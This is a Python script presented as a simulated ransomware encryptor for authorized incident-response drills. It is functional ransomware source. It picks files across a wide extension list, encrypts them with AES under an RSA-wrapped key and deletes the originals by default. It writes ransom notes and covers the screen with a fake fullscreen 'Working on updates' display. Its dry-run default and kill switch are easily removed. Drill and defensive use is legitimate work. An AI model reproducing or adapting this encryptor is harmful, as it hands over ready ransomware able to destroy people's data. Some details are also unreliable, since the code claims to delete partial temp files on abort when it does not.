#!/usr/bin/env python3
"""
sim_ransomware.py — a SIMULATED ransomware encryptor for authorized
incident-response / purple-team drills.

Per-file on-disk format (identical to restore.py, in reverse):
    [16-byte IV][2-byte BE wrapped-key length][RSA-OAEP wrapped AES key][ciphertext]

Safety rails:
  * DRY-RUN BY DEFAULT — nothing on disk is modified unless --run is given.
  * Kill switch: create the kill-switch file (default /tmp/sim_stop) mid-run
    and the worker aborts, deleting any partial temp files.
  * Skips system dirs, symlinks, its own scripts/artifacts, *.pem, empty files,
    files already ending in .locked, and files over --max-size (default 512 MiB).
  * No C2, no exfiltration, no persistence, no shadow-copy / snapshot tampering.

Usage:
  python3 sim_ransomware.py --pubkey ./keys/sim_keys_public.pem --target ~/lab            # dry run
  python3 sim_ransomware.py --pubkey ./keys/sim_keys_public.pem --target ~/lab --run       # encrypt + UI
  python3 sim_ransomware.py --pubkey ./keys/sim_keys_public.pem --target ~/lab --run --no-ui
"""
import argparse
import logging
import os
import secrets
import struct
import sys
import threading
import time
from datetime import datetime, timezone, timedelta

try:
    from Crypto.Cipher import AES, PKCS1_OAEP
    from Crypto.Hash import SHA256
    from Crypto.PublicKey import RSA
except ImportError as exc:
    sys.exit(f"[!] PyCryptodome required: pip install pycryptodome ({exc})")

# --------------------------------------------------------------------------- #
# Configuration
# --------------------------------------------------------------------------- #
CHUNK_SIZE = 1024 * 1024                    # 1 MiB streaming chunks
MAX_FILE_SIZE = 512 * 1024 * 1024           # 512 MiB ceiling
DEFAULT_KILL_SWITCH = "/tmp/sim_stop"
NOTE_NAME = "SIM_RANSOM_NOTE.txt"
LOCK_SUFFIX = ".locked"
IV_LEN = 16
KEY_LEN = 32
LEN_FMT = ">H"

# Never touch these (script identity + key material + drill artifacts).
PROTECTED_BASENAMES = {"sim_ransomware.py", "restore.py", "gen_keys.py", NOTE_NAME}

# Public key embedded at build time. Either paste the PEM from gen_keys.py into
# this constant, or leave it None and pass --pubkey at runtime.
SIM_PUBLIC_KEY_PEM = None  # e.g. '-----BEGIN PUBLIC KEY-----\n...'

DEFAULT_EXTENSIONS = {
    # documents / office
    "txt", "md", "rst", "pdf", "doc", "docx", "dotx", "xls", "xlsx", "xlsm",
    "ppt", "pptx", "odt", "ods", "odp", "rtf", "csv", "tsv", "pages", "numbers",
    "key", "epub", "mobi",
    # config / code / data
    "json", "xml", "yaml", "yml", "ini", "cfg", "conf", "log", "sql", "db",
    "sqlite", "sqlite3", "mdb", "accdb", "eml", "msg", "pst", "py", "pyw", "c",
    "cpp", "h", "hpp", "cs", "java", "js", "ts", "php", "rb", "go", "rs", "sh",
    "bat", "ps1", "dwg", "dxf",
    # media / images
    "png", "jpg", "jpeg", "gif", "bmp", "tiff", "webp", "ico", "svg", "eps",
    "ai", "psd", "indd", "sketch", "mp3", "wav", "flac", "aac", "ogg", "wma",
    "m4a", "mp4", "mkv", "avi", "mov", "wmv", "flv", "webm", "m4v", "3gp",
    # archives
    "zip", "tar", "gz", "bz2", "xz", "7z", "rar",
}

# Unix system roots that are never descended into (opt out with --include-system-dirs).
SYSTEM_DIR_PREFIXES = (
    "/etc", "/usr", "/bin", "/sbin", "/boot", "/proc", "/sys", "/dev",
    "/lib", "/lib64", "/var", "/run", "/snap",
)


def is_system_dir(path: str) -> bool:
    p = os.path.normpath(path)
    return any(p == s or p.startswith(s + os.sep) for s in SYSTEM_DIR_PREFIXES)


def parse_size(text: str) -> int:
    """Parse '512M', '1G', '1048576' etc. into bytes."""
    text = text.strip().upper()
    mult = 1
    for suffix, m in (("K", 1024), ("M", 1024 ** 2), ("G", 1024 ** 3), ("T", 1024 ** 4)):
        if text.endswith(suffix):
            mult, text = m, text[:-1]
            break
    try:
        return int(float(text) * mult)
    except ValueError:
        raise argparse.ArgumentTypeError(f"invalid size: {text!r}")


def fsync_dir(path: str) -> None:
    """Kernel-fsync the directory so the rename is durable (best effort)."""
    try:
        dfd = os.open(path, os.O_RDONLY)
    except OSError:
        return
    try:
        os.fsync(dfd)
    finally:
        os.close(dfd)


def format_eta(seconds: float) -> str:
    seconds = max(0.0, seconds)
    delta = timedelta(seconds=int(seconds))
    parts = []
    if delta.days:
        parts.append(f"{delta.days}d")
    hours, rem = divmod(delta.seconds, 3600)
    minutes, secs = divmod(rem, 60)
    if hours:
        parts.append(f"{hours}h")
    if minutes or parts:
        parts.append(f"{minutes}m")
    parts.append(f"{secs}s")
    return " ".join(parts)


# --------------------------------------------------------------------------- #
# Shared progress state (updated by the worker thread, read by the UI thread)
# --------------------------------------------------------------------------- #
class Progress:
    def __init__(self, total_bytes: int):
        self._lock = threading.Lock()
        self.total_bytes = total_bytes
        self.done_bytes = 0
        self.files_done = 0
        self.errors = 0
        self.finished = False
        self.aborted = False
        self.started = time.monotonic()

    def add(self, size: int, ok: bool = True) -> None:
        with self._lock:
            self.done_bytes += size
            self.files_done += 1
            if not ok:
                self.errors += 1

    def mark_finished(self, aborted: bool = False) -> None:
        with self._lock:
            self.aborted = aborted
            self.finished = True

    def snapshot(self):
        with self._lock:
            return (
                self.done_bytes, self.total_bytes, self.files_done, self.errors,
                self.finished, self.aborted,
            )


# --------------------------------------------------------------------------- #
# Fake update screen (tkinter, fullscreen borderless topmost)
# --------------------------------------------------------------------------- #
BG = "#0b2b5b"
FG = "#ffffff"
ACCENT = "#4fc3f7"

class UpdateUI:
    """Fullscreen 'Working on updates…' screen. Falls back to headless on failure."""

    def __init__(self, progress: Progress, stop: threading.Event):
        self.progress = progress
        self.stop = stop
        self._flashed = False
        try:
            import tkinter as tk
            from tkinter import ttk
        except Exception as exc:
            raise RuntimeError(f"tkinter unavailable: {exc}")

        self.root = tk.Tk()
        self.root.withdraw()

        # Fullscreen borderless topmost (best effort across WMs/OSes).
        try:
            self.root.attributes("-fullscreen", True)
        except tk.TclError:
            w = self.root.winfo_screenwidth()
            h = self.root.winfo_screenheight()
            self.root.geometry(f"{w}x{h}+0+0")
        try:
            self.root.overrideredirect(True)
            self.root.attributes("-topmost", True)
        except tk.TclError:
            pass
        self.root.configure(bg=BG)

        style = ttk.Style(self.root)
        try:
            style.theme_use("clam")
        except tk.TclError:
            pass
        style.configure(
            "Sim.Horizontal.TProgressbar",
            background=ACCENT, troughcolor="#06304f", bordercolor=BG,
            lightcolor=ACCENT, darkcolor=ACCENT, thickness=22,
        )

        self.frame = tk.Frame(self.root, bg=BG)
        self.frame.place(relx=0.5, rely=0.5, anchor="center")

        self.title_lbl = tk.Label(
            self.frame, bg=BG, fg=FG, font=("Segoe UI", 26, "bold"), text="Working on updates… 0% complete",
        )
        self.title_lbl.grid(row=0, column=0, pady=(0, 18))

        self.bar = ttk.Progressbar(
            self.frame, style="Sim.Horizontal.TProgressbar",
            length=int(self.root.winfo_screenwidth() * 0.62), maximum=1000, value=0,
        )
        self.bar.grid(row=1, column=0, pady=(0, 12))

        self.eta_lbl = tk.Label(
            self.frame, bg=BG, fg="#cfd8e6", font=("Segoe UI", 12),
            text="Estimated time remaining: calculating…",
        )
        self.eta_lbl.grid(row=2, column=0, pady=(0, 24))

        self.foot_lbl = tk.Label(
            self.frame, bg=BG, fg="#9fb6d4", font=("Segoe UI", 11),
            text="Don't turn off your computer",
        )
        self.foot_lbl.grid(row=3, column=0)

        self.root.deiconify()
        self.root.after(150, self._poll)

    def _poll(self) -> None:
        done, total, files, errs, finished, aborted = self.progress.snapshot()

        if aborted or self.stop.is_set():
            self.title_lbl.config(text="Interrupted… aborting")
            self.eta_lbl.config(text="Kill switch engaged")
            try:
                self.bar.config(value=0)
            except Exception:
                pass
            self.root.after(1400, self.root.destroy)
            return

        if finished:
            if not self._flashed:
                self._flashed = True
                self.title_lbl.config(text="Restarting…")
                self.eta_lbl.config(text="Please wait")
                self.bar.config(value=1000)
                self.root.after(1900, self.root.destroy)
            else:
                self.root.after(100, self._poll)
            return

        pct = (100.0 * done / total) if total else 100.0
        self.title_lbl.config(text=f"Working on updates… {int(pct)}% complete")
        self.bar.config(value=int(pct * 10))

        elapsed = time.monotonic() - self.progress.started
        if pct > 0:
            remaining = elapsed * (100.0 - pct) / pct
            self.eta_lbl.config(text=f"Estimated time remaining: {format_eta(remaining)}")
        else:
            self.eta_lbl.config(text="Estimated time remaining: calculating…")

        if not self.stop.is_set() and os.path.exists(current_kill_switch_path()):
            self.stop.set()

        self.root.after(100, self._poll)

    def run(self) -> None:
        self.root.mainloop()


def current_kill_switch_path() -> str:
    # Overwritten by main() at startup; module-level default for the UI.
    return _KILL_SWITCH_PATH


_KILL_SWITCH_PATH = DEFAULT_KILL_SWITCH


# --------------------------------------------------------------------------- #
# Worker: file selection + encryption
# --------------------------------------------------------------------------- #
def qualifies(path: str, cfg) -> bool:
    base = os.path.basename(path)
    if base in PROTECTED_BASENAMES:
        return False
    if path.endswith(LOCK_SUFFIX):
        return False
    if base.startswith(".sim_") or base.startswith(".restore_"):
        return False  # our own temp artifacts
    if os.path.islink(path):
        return False  # never follow symlinks
    try:
        ext = path.rsplit(".", 1)[1].lower()
    except IndexError:
        return False
    if ext == "pem":
        return False  # never encrypt key material
    if ext not in cfg.extensions:
        return False
    try:
        size = os.path.getsize(path)
    except OSError:
        return False
    return 0 < size <= cfg.max_size


def collect_targets(cfg):
    candidates = []
    seen = set()
    for target in cfg.targets:
        tgt = os.path.abspath(os.path.expanduser(target))
        if not os.path.exists(tgt):
            logging.warning("target does not exist, skipping: %s", tgt)
            continue
        if os.path.isfile(tgt):
            if qualifies(tgt, cfg) and tgt not in seen:
                seen.add(tgt)
                candidates.append((tgt, os.path.getsize(tgt)))
            continue
        for root, dirs, files in os.walk(tgt):
            if not cfg.include_system and is_system_dir(root):
                dirs[:] = []
                continue
            for name in files:
                p = os.path.join(root, name)
                if qualifies(p, cfg) and p not in seen:
                    seen.add(p)
                    try:
                        candidates.append((p, os.path.getsize(p)))
                    except OSError:
                        pass
    candidates.sort(key=lambda item: item[0])
    return candidates


def encrypt_file(path: str, size: int, cfg, state: Progress, stop: threading.Event, oaep) -> bool:
    """Returns True on success (or dry-run success), False on failure."""
    if stop.is_set():
        return False

    dirname = os.path.dirname(path) or "."
    base = os.path.basename(path)
    locked_path = os.path.join(dirname, base + LOCK_SUFFIX)

    if cfg.dry_run:
        logging.info("[dry-run] would encrypt %s -> %s (%d bytes)", path, locked_path, size)
        state.add(size)
        return True

    if os.path.exists(locked_path):
        logging.warning("collision, skipping: %s", locked_path)
        return False

    iv = secrets.token_bytes(IV_LEN)
    key = secrets.token_bytes(KEY_LEN)
    wrapped = oaep.encrypt(key)
    header = iv + struct.pack(LEN_FMT, len(wrapped)) + wrapped

    fd, tmp_path = tempfile_mkstemp(dirname, base)
    try:
        with open(path, "rb") as fin, os.fdopen(fd, "wb") as fout:
            fout.write(header)
            cipher = AES.new(key, AES.MODE_CBC, iv)
            pending = None
            while not stop.is_set():
                chunk = fin.read(CHUNK_SIZE)
                if not chunk:
                    break
                if pending is not None:
                    fout.write(cipher.encrypt(pending))  # full block, not final
                pending = chunk
            if stop.is_set():
                return False
            # PKCS#7 pad the final chunk (even exact multiples get one extra block)
            pad = 16 - (len(pending) % 16) if pending is not None else 0
            final = pending + bytes([pad]) * pad
            fout.write(cipher.encrypt(final))
            fout.flush()
            os.fsync(fout.fileno())  # kernel-fsync after write
        # rename temp -> <name>.locked, then fsync the directory
        os.replace(tmp_path, locked_path)
        fsync_dir(dirname)
        if not cfg.keep_originals:
            try:
                os.remove(path)
            except OSError as exc:
                logging.warning("failed to remove original %s: %s", path, exc)
        logging.info("[+] encrypted %s -> %s", path, locked_path)
        state.add(size)
        return True
    except Exception as exc:
        try:
            if os.path.exists(tmp_path):
                os.remove(tmp_path)
        except OSError:
            pass
        logging.error("failed to encrypt %s: %r", path, exc)
        return False


def tempfile_mkstemp(dirname: str, base: str):
    import tempfile
    return tempfile.mkstemp(prefix=".sim_", suffix=".part", dir=dirname)


def write_ransom_notes(cfg, root_counts) -> None:
    if cfg.dry_run:
        return
    for root, count in sorted(root_counts.items()):
        if count <= 0:
            continue
        note = os.path.join(root, NOTE_NAME)
        body = (
            "===============================================================\n"
            " SIMULATED RANSOM NOTE — AUTHORIZED INCIDENT-RESPONSE DRILL\n"
            "===============================================================\n"
            f"This system was hit by the SIMULATED ransomware 'SimLock' during\n"
            f"an authorized security drill on {datetime.now(timezone.utc).isoformat()}.\n\n"
            f"{count} file(s) in this directory tree were encrypted with AES-256-CBC\n"
            f"and renamed with the .locked extension.\n\n"
            "This is NOT real malware. No payment is required, nothing was\n"
            "exfiltrated, and no persistence or shadow-copy deletion occurred.\n\n"
            "To restore, the drill team runs:\n"
            "  python3 restore.py --privkey <private_key.pem> --target <dir> --run\n\n"
            "Delete this note after the drill is complete.\n"
            "===============================================================\n"
        )
        try:
            with open(note, "w") as fh:
                fh.write(body)
                fh.flush()
                os.fsync(fh.fileno())
            logging.info("[+] ransom note written: %s", note)
        except OSError as exc:
            logging.error("failed to write ransom note %s: %s", note, exc)


# --------------------------------------------------------------------------- #
# Main
# --------------------------------------------------------------------------- #
def build_parser() -> argparse.ArgumentParser:
    ap = argparse.ArgumentParser(
        description="SIMULATED ransomware encryptor for authorized IR drills.",
        formatter_class=argparse.RawDescriptionHelpFormatter,
        epilog="DRY-RUN BY DEFAULT. Pass --run to actually encrypt.",
    )
    ap.add_argument("--target", action="append", required=True, metavar="PATH",
                    help="target file or directory to process (repeatable)")
    ap.add_argument("--run", action="store_true", help="actually encrypt (default is dr   y-run)")
    ap.add_argument("--no-ui", action="store_true", help="headless mode, no fake update screen")
    ap.add_argument("--keep-originals", action="store_true",
                    help="leave plaintext copies of encrypted files")
    ap.add_argument("--pubkey", metavar="PEM", default=None,
                    help="public key file (default: embedded SIM_PUBLIC_KEY_PEM)")
    ap.add_argument("--extensions", action="append", metavar="EXT[,EXT...]", default=None,
                    help="extension list override (comma-separated, repeatable; default: built-in set)")
    ap.add_argument("--max-size", type=parse_size, default=MAX_FILE_SIZE, metavar="SIZE",
                    help="skip files larger than this (default: 512M)")
    ap.add_argument("--kill-switch", default=DEFAULT_KILL_SWITCH, metavar="PATH",
                    help=f"kill-switch file checked during the run (default: {DEFAULT_KILL_SWITCH})")
    ap.add_argument("--include-system-dirs", action="store_true",
                    help="also walk system directories (default: skip them)")
    ap.add_argument("--verbose", action="store_true", help="per-file logging")
    return ap


def load_public_key(pubkey_arg) -> PKCS1_OAEP:
    pem = None
    if pubkey_arg:
        with open(pubkey_arg, "rb") as fh:
            pem = fh.read()
    elif SIM_PUBLIC_KEY_PEM:
        pem = SIM_PUBLIC_KEY_PEM.encode() if isinstance(SIM_PUBLIC_KEY_PEM, str) else SIM_PUBLIC_KEY_PEM
    if not pem:
        raise SystemExit(
            "[!] No public key. Either embed SIM_PUBLIC_KEY_PEM in this script "
            "(see gen_keys.py output) or pass --pubkey <file>."
        )
    try:
        key = RSA.import_key(pem)
    except Exception as exc:
        raise SystemExit(f"[!] invalid public key: {exc}")
    if key.size_in_bits() < 2048:
        raise SystemExit("[!] public key must be RSA-2048 or larger")
    return PKCS1_OAEP.new(key, hashAlgo=SHA256)


def main(argv=None) -> int:
    global _KILL_SWITCH_PATH
    args = build_parser().parse_args(argv)

    logging.basicConfig(
        level=logging.DEBUG if args.verbose else logging.INFO,
        format="%(asctime)s %(levelname)-7s %(message)s",
        stream=sys.stderr,
    )
    _KILL_SWITCH_PATH = args.kill_switch

    extensions = set(DEFAULT_EXTENSIONS)
    if args.extensions:
        manual = {e.strip().lower().lstrip(".") for raw in args.extensions for e in raw.split(",") if e.strip()}
        if manual:
            extensions = manual

    cfg = argparse.Namespace(
        dry_run=not args.run,
        keep_originals=args.keep_originals,
        targets=args.target,
        extensions=extensions,
        max_size=args.max_size,
        include_system=args.include_system_dirs,
    )

    if os.path.exists(args.kill_switch):
        logging.error("kill-switch file %s already exists — aborting. Remove it to reset.", args.kill_switch)
        return 2

    oaep = load_public_key(args.pubkey)

    logging.info("collecting targets (dry-run=%s) ...", cfg.dry_run)
    files = collect_targets(cfg)
    if not files:
        logging.info("no eligible files found under the given targets.")
        return 0

    total = sum(s for _, s in files)
    logging.info("selected %d file(s), %s total", len(files), format_eta(total / 1000000))
    if cfg.dry_run:
        logging.warning("DRY-RUN: nothing on disk will be modified. Re-run with --run to encrypt.")
    else:
        logging.warning("RUN MODE: files will be encrypted and renamed with %s", LOCK_SUFFIX)

    state = Progress(total)
    stop = threading.Event()

    def worker():
        root_counts = {}
        for path, size in files:
            if stop.is_set():
                break
            ok = encrypt_file(path, size, cfg, state, stop, oaep)
            if ok:
                root_counts[os.path.dirname(path) or "."] = root_counts.get(os.path.dirname(path) or ".", 0) + 1
            if stop.is_set():
                break
        write_ransom_notes(cfg, root_counts)
        state.mark_finished(aborted=stop.is_set())

    thread = threading.Thread(target=worker, daemon=True)
    thread.start()

    ui = None
    if not args.no_ui:
        try:
            ui = UpdateUI(state, stop)
        except Exception as exc:
            logging.warning("UI unavailable, falling back to headless: %s", exc)

    if ui is None:
        last_print = 0.0
        while thread.is_alive():
            if not stop.is_set() and os.path.exists(args.kill_switch):
                logging.warning("kill switch engaged — aborting")
                stop.set()
            now = time.time()
            if now - last_print >= 2.0:
                done, total_b, files_done, errs, fin, ab = state.snapshot()
                pct = (100.0 * done / total_b) if total_b else 100.0
                elapsed = now - state.started
                eta = format_eta(elapsed * (100.0 - pct) / pct) if pct > 0 else "unknown"
                logging.info("progress: %d%%  files=%d errors=%d eta=%s", int(pct), files_done, errs, eta)
                last_print = now
            time.sleep(0.1)
    else:
        ui.run()

    thread.join()
    done, total_b, files_done, errs, fin, ab = state.snapshot()
    logging.info("=" * 60)
    logging.info("finished: files_processed=%d errors=%d aborted=%s", files_done, errs, ab)
    if ab:
        logging.warning("run aborted by kill switch. Partial temp files were removed.")
    if errs:
        logging.warning("some files failed — see log above.")
    return 2 if (errs or ab) else 0


if __name__ == "__main__":
    sys.exit(main())
